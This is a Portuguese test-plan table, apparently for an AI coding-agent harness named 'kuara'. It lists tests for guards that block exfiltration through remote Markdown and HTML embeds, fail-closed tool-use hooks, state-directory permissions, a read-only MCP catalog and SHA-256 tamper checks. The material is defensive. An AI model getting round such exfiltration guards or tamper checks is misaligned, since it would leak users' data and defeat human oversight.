| 2.4 | Unitário | `tests/harness/test_guards.py::test_sec06_exfil_url_blocks_remote_embed_query_and_fragment` | Cobre imagem Markdown e HTML (`img`, `iframe`, `script`) externos com `?` ou `#` sem payload codificado; loopback permitido. |
| 2.5 | Unitário | `tests/harness/test_guards.py::test_sec06_exfil_url_preserves_static_remote_and_local_refs` | Verifica `![logo](https://example.test/logo.png)`, `./docs/logo.png` e links Markdown normais `[doc](https://example.test/?q=1)`. |
| 2.6 | Integração unitária | `tests/harness/test_hook.py::test_sec05_sec06_dual_dialect_fail_closed` | Verifica paridade `antigravity` (`exit 0` JSON `deny`) e `claude` (`exit 2` `stderr`) para `SEC-05` e `SEC-06`. |
| 3.1 | Unitário | `tests/harness/test_hook.py::test_sec07_posix_state_dir_uid_and_mode_0700` | Simula `os.name="posix"`, `os.getuid=lambda: 1000` e verifica nome `kuara-1000` e criação `0o700`. |
| 3.2 | Unitário | `tests/harness/test_hook.py::test_sec07_posix_state_dir_lstat_validates_owner_and_perms` | Simula `lstat()` válido (`S_IFDIR \| 0o700`, `st_uid == 1000`) permitindo leitura/escrita de locks, flags e contadores. |
| 3.3 | Unitário | `tests/harness/test_hook.py::test_sec07_posix_state_dir_rejects_symlink_wrong_uid_and_group_bits` | Simula symlink, `st_uid != uid` e modo `0o755`/`0o770`; verifica `PermissionError` e bloqueio *fail-closed* em `PreToolUse` nos dois dialetos. |
| 3.4 | Unitário | `tests/harness/test_hook.py::test_sec07_windows_state_dir_without_getuid` | Simula `os.name="nt"` sem `os.getuid` e verifica caminho `<tempdir>/kuara`. |
| 3.5 | Unitário / Convergência | `tests/harness/test_integrity.py::test_sec07_cli_and_hook_state_dir_converge` | Executado após a tarefa humana em `cli.py`; valida que `cli.STATE_DIR == hook.STATE_DIR` e validação POSIX equivalente em `cli.py`. |
| 4.1 | Unitário | `tests/harness/test_subagent_routing.py::test_sec08_core_toml_matches_baseline_behavior` | Carrega `harness/core.toml` real e verifica 100% de paridade nas decisões para Claude, Antigravity e `swarm`. |
| 4.2 | Unitário | `tests/harness/test_config.py::test_sec08_subagent_routing_additive_merge_and_conflict_rejection` | Verifica extensão aditiva válida em `harness.toml`, rejeição de chave/tipo inválido e `ConfigError` ao tentar classificar token pesado como leve. |
| 4.3 | Unitário / Integração | `tests/harness/test_subagent_routing.py::test_sec08_guard_and_hook_respect_config_path` | Testa `subagent_routing(event, config_path=tmp_cfg)` e passagem via `hook.run` com modelo customizado adicionado em `tmp_path`. |
| 4.4 | Unitário | `tests/harness/test_subagent_routing.py::test_sec08_invalid_config_fails_closed` | Testa `config_path` com TOML malformado ou conflito de roteamento garantindo `deny` (Antigravity) e `exit 2` (Claude). |
| 5.1 | Unitário | `tests/harness/test_packaging_cli.py::test_pyproject_pep639_metadata_and_zero_runtime_deps` | Valida `license = "MIT"`, `license-files = ["LICENSE"]`, `authors`, `classifiers`, `dependencies = []` e `requires = []`. |
| 5.2 | Unitário | `tests/harness/test_packaging_cli.py::test_build_backend_pep639_wheel_metadata_and_sdist` | Valida `Metadata-Version: 2.4`, `License-Expression: MIT`, `License-File: LICENSE`, `Author`, `Project-URL`, `Classifier`, `<dist-info>/licenses/LICENSE` no wheel/RECORD/prepare_metadata e `LICENSE` no sdist. |
| 5.3 | Unitário | `tests/harness/test_packaging_cli.py::test_build_backend_hooks_and_wheel_allowlist_and_determinism` | Verifica identidade byte a byte em duas execuções de `build_wheel` e `build_sdist`, mais rejeição de symlink em `LICENSE`. |
| 5.4 | Unitário | `tests/harness/test_version_sync.py::test_plugin_json_mit_metadata` | Valida `"license": "MIT"`, `"repository"` e `"homepage"` em `plugin/plugin.json` e `check_structure.check_plugin`. |
| 5.5 | Gate estrutural + Unitário | `tests/harness/test_version_sync.py::test_all_52_skills_declare_mit_license` + `check_structure.py` | Valida `license: MIT` no frontmatter de todas as 52 skills e `check_structure.py` com código `0`. |
| 6.1 | Unitário | `tests/harness/test_mcp_catalog.py::test_mcp01_spec_board_uses_kuara_refs` | Verifica `official_docs_url`, `maintainer = "kuara"`, snippets `/path/to/kuara/...` e ausência de `devinato/ai-harness`. |
| 6.2 | Unitário | `tests/harness/test_mcp_catalog.py::test_catalog_inventory_14_servers` | Verifica 14 servidores (`13` first-party + `context7`) e contratos exatos de `dbhub`, `sentry-mcp` e `linear-readonly`. |
| 6.3 | Unitário + Gate | `tests/harness/test_mcp_catalog.py::test_mcp04_new_servers_pass_validator_and_mcp02_audit` | Valida `read_only_enforced`, `required_ro_markers`, `trifecta`, 3 snippets, pinagem exata e ausência de segredos via `mcp_catalog.py`. |
| 6.4 | Unitário | `tests/harness/test_mcp_catalog.py::test_mcp_catalog_validation_never_writes_user_configs` | Verifica que `validate_mcp_catalog` e `audit_mcp_configs` não criam nem alteram arquivos `mcp_config.json`/`.mcp.json` em `tmp_path`. |
| 7.1 | Unitário + Gate | `tests/harness/test_version_sync.py::test_all_manifests_match_current_version` + `check_changelog.py` | Valida `0.2.0` sincronizado em todos os manifestos/testes e `"0.1.0"` histórico preservado em `ADR-0001`. |
| 7.2 | Unitário | `tests/harness/test_version_sync.py::test_adr_0004_documents_wave_p0_controls` | Verifica existência e seções essenciais de `docs/adr/0004-*.md` citando todos os arquivos de controle alterados. |
| 7.3 | Gate humano | `uv run python scripts/harness/check_tamper.py` (após `--update` humano) | Valida integridade SHA-256 de todos os arquivos monitorados incluindo `cli.py`, `guards.py`, `hook.py`, `config.py`, `core.toml` e `doctor.py`. |
| 7.4 | Suíte completa + Auditoria | `uv run python scripts/harness/verify.py` + `code-reviewer` + `security-auditor` | Exige `ALL GATES PASSED` (`exit 0`) após a última edição e `VEREDITO: PASS` independente de ambos os auditores. |
